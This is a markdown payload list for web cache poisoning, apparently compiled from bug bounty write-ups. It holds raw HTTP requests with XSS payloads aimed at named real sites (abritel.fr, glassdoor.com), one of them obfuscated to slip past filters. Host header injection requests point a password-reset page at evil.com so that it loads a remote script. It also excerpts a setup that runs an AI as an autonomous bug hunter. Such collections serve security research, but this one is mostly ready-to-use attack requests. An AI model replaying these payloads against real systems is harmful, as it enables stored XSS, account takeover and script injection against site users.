# Payloads — cache-poisoning

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. Cache Poisoning Allows Stored XSS Via hav Cookie Parameter (To Account Takeover)
- Source: `telegram writeups (verbatim excerpts)`

```
GET /annonces/location-vacances/france_midi-pyrenees_46_stcere_dt0.php.js?xxxd HTTP/2
Host: www.abritel.fr
Cookie: hav=xss"</sc"ript><sv"g/onloa"d=aler"t"(document.doma"in)>
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:78.0) Gecko/20100101 Firefox/78.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: https://www.abritel.fr/signup?enable_registration=true&redirectTo=%2Fsearch%2Fkeywords%3Asoissons-france-%28xss%29%2FminNightlyPrice%2F0%3FpetIncluded%3Dfalse%26filterByTotalPrice%3Dtrue%26ssr%3Dtrue&referrer_page_location=serp
Upgrade-Insecure-Requests: 1
Te: trailers
```

## 2. Cache Poisoning Allows Stored XSS Via hav Cookie Parameter (To Account Takeover)
- Source: `telegram writeups (verbatim excerpts)`

```
Cookie: hav=xss"</script><svg/onload=alert(document.domain)>
```

## 3. Cache Poisoning Allows Stored XSS Via hav Cookie Parameter (To Account Takeover)
- Source: `telegram writeups (verbatim excerpts)`

```
var hav="xss</script><svg/onload=alert(document.domain)>"
```

## 4. - **Author/Published (RSS):** Exript / Sat, 19 Sep 2026 19:09:01 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
client_ip = request.headers.get("X-Forwarded-For")
if client_ip and client_ip.startswith("10."):
    return admin_panel()
else:
    return "Access denied"
```

## 5. Web cache poisoning explained
- Source: `telegram writeups (verbatim excerpts)`

```
GET /example-page HTTP/1.1
Host: www.example.com
User-Agent: Mozilla/5.0
```

## 6. Web cache poisoning explained
- Source: `telegram writeups (verbatim excerpts)`

```
GET /example-page HTTP/1.1
Host: www.example.com
User-Agent: MaliciousBot/1.0
```

## 7. Web cache poisoning explained
- Source: `telegram writeups (verbatim excerpts)`

```
GET /home HTTP/1.1
Host: www.example.com
Accept-Language: en
```

## 8. Web cache poisoning explained
- Source: `telegram writeups (verbatim excerpts)`

```
GET /home HTTP/1.1
Host: www.example.com
Accept-Language: fr<script>alert('Hacked')</script>
```

## 9. Web cache poisoning explained
- Source: `telegram writeups (verbatim excerpts)`

```
GET /home HTTP/1.1
Host: www.example.com
Accept-Language: en
```

## 10. Web cache poisoning explained
- Source: `telegram writeups (verbatim excerpts)`

```
GET /home HTTP/1.1
Host: www.example.com
Accept-Language: en
```

## 11. Web Cache Poisoning : Ancaman di Balik Kecepatan
- Source: `telegram writeups (verbatim excerpts)`

```
GET /member/home/index.htm/x.jpeg?t=2021111121 HTTP/2
Host: www.glassdoor.com
X-Forwarded-For: xss 
X-Forwarded-For: xss><svg/onload=globalThis[`al`+/ert/.source]`1`// 
X-Forwarded-For: > 
Cookie: gdId=xss</script%20
```

## 12. Advanced Techniques and Emerging Trends in Web Cache Poisoning
- Source: `telegram writeups (verbatim excerpts)`

```
GET /page HTTP/1.1
Host: evil.com
```

## 13. Cross-Site Scripting via Web Cache Poisoning and WAF bypass
- Source: `telegram writeups (verbatim excerpts)`

```
<?php header('HTTP/1.0 404 Not Found'); ?>
<html prefix="og: https://ogp.me/ns#">
<head>
<title>PoC Redacted</title>
<meta property="og:title" content="The Rock" />
<meta property="og:type" content="video.movie" />
<meta property="og:url" content="<?php echo $_SERVER['REQUEST_URI']; ?>" />
<meta property="og:image" content="https://ia.media-imdb.com/images/rock.jpg" />
</head>
<body>
PoC <pre>$_SERVER['REQUEST_URI'];</pre>
</body>
</html>
```

## 14. Two Bytes, Five Minutes
- Source: `telegram writeups (verbatim excerpts)`

```
K="${BASE}/news?cbz=${TOKEN}"
CONTROL="${BASE}/news?cbz=${TOKEN}-control"
```

## 15. $1,250 worth of Host Header Injection
- Source: `telegram writeups (verbatim excerpts)`

```
GET /page HTTP/1.1
Host: www.example.com
```

## 16. $1,250 worth of Host Header Injection
- Source: `telegram writeups (verbatim excerpts)`

```
GET /page HTTP/1.1
Host: malicious.com
```

## 17. $1,250 worth of Host Header Injection
- Source: `telegram writeups (verbatim excerpts)`

```
GET /account/forgotpassword HTTP/2
Host: target.com
X-Forwarded-Host: evil.com
Cookie: asd=1234;
Accept: text/html,application/xhtml+xml,application/xml;
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
```

## 18. $1,250 worth of Host Header Injection
- Source: `telegram writeups (verbatim excerpts)`

```
HTTP/1.1 200 Ok
...
Response Headers
...
<html>
<head>
<title>Web Page</title>
<script src="https://evil.com/index.php">
<html>
```

## 19. Web-Cache Poisoning $$$? Worth it?
- Source: `telegram writeups (verbatim excerpts)`

```
GET /redacted-page1 HTTP/1.1
Host: www.redacted.com
Accept-Encoding: gzip, deflate
Accept: */*
Accept-Language: en
User-Agent: Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Win64; x64; Trident/5.0)
Connection: close
Referer: https://www.redacted.com/
Cookie: _TO_AB_Testing=14
```

## 20. I Turned Claude into an Autonomous Bug Bounty Hunter with 124 Skills, 3 Hooks, and a Kali Container
- Source: `telegram writeups (verbatim excerpts)`

```
/engage-scope acme      → interactive setup, scope.json
/web2-recon             → subfinder → dnsx → httpx →
                          katana → waymore → gf
[hunt skills fire       → auto-routed as you describe
 automatically]           what you're seeing]
/triage-validation      → 7-Question Gate kills weak findings
/evidence-hygiene       → redact cookies & PII
/report-writing         → CVSS 3.1, impact-first, PoC
```

## 21. How I Turned an “Invisible” Header into a $$$ Bug Bounty!
- Source: `telegram writeups (verbatim excerpts)`

```
GET / HTTP/1.1
Host: target.com
X-Original-URL: /admin
```

## 22. How I Turned an “Invisible” Header into a $$$ Bug Bounty!
- Source: `telegram writeups (verbatim excerpts)`

```
GET / HTTP/1.1
Host: target.com
X-Original-URL: /evilpage
```

## 23. How I Turned an “Invisible” Header into a $$$ Bug Bounty!
- Source: `telegram writeups (verbatim excerpts)`

```
GET / HTTP/1.1
Host: target.com
X-Original-URL: /evilpage
```

## 24. How I Turned an “Invisible” Header into a $$$ Bug Bounty!
- Source: `telegram writeups (verbatim excerpts)`

```
GET / HTTP/1.1
Host: target.com
```
